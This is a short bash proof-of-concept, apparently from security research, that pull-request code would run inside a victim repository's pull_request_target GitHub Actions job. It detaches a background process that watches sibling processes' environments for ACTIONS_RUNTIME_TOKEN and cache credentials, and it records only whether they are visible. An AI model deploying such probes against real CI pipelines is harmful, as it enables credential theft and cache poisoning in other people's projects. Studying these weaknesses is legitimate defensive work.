#!/usr/bin/env bash
# PR-controlled, runs in the victim's pull_request_target job.
# Reports ONLY whether the Actions cache credential is visible to a sibling process
# during a later step. It never prints, stores, or transmits any token value — it
# records yes/no and the variable NAMES it saw.
set -u
OUT="$RUNNER_TEMP/probe-result.txt"
echo "probe starting" > "$OUT"

(
  # Watch ~120s so the window covers the later actions/cache steps.
  for _ in $(seq 1 60); do
    seen=""
    for pid in $(ps -axo pid=); do
      # ps eww shows a process's environment only when it's the same user as us,
      # so this reveals the runner's own step processes, not other users'.
      envtext=$(ps eww -o command= -p "$pid" 2>/dev/null) || continue
      for name in ACTIONS_RUNTIME_TOKEN ACTIONS_CACHE_URL ACTIONS_RESULTS_URL ACTIONS_RUNTIME_URL; do
        case "$envtext" in
          *"$name="*)
            case " $seen " in
              *" $name "*) ;;                 # already noted
              *) seen="$seen $name" ;;
            esac
            ;;
        esac
      done
    done
    if [ -n "$seen" ]; then
      echo "cache credentials visible to a sibling process: YES" > "$OUT"
      echo "variable names seen:$seen  (values NOT recorded)" >> "$OUT"
      exit 0
    fi
    sleep 2
  done
  echo "cache credentials visible to a sibling process: NO (within the 120s window)" > "$OUT"
) >/dev/null 2>&1 &
disown 2>/dev/null || true

echo "PR step done; probe watching in the background"
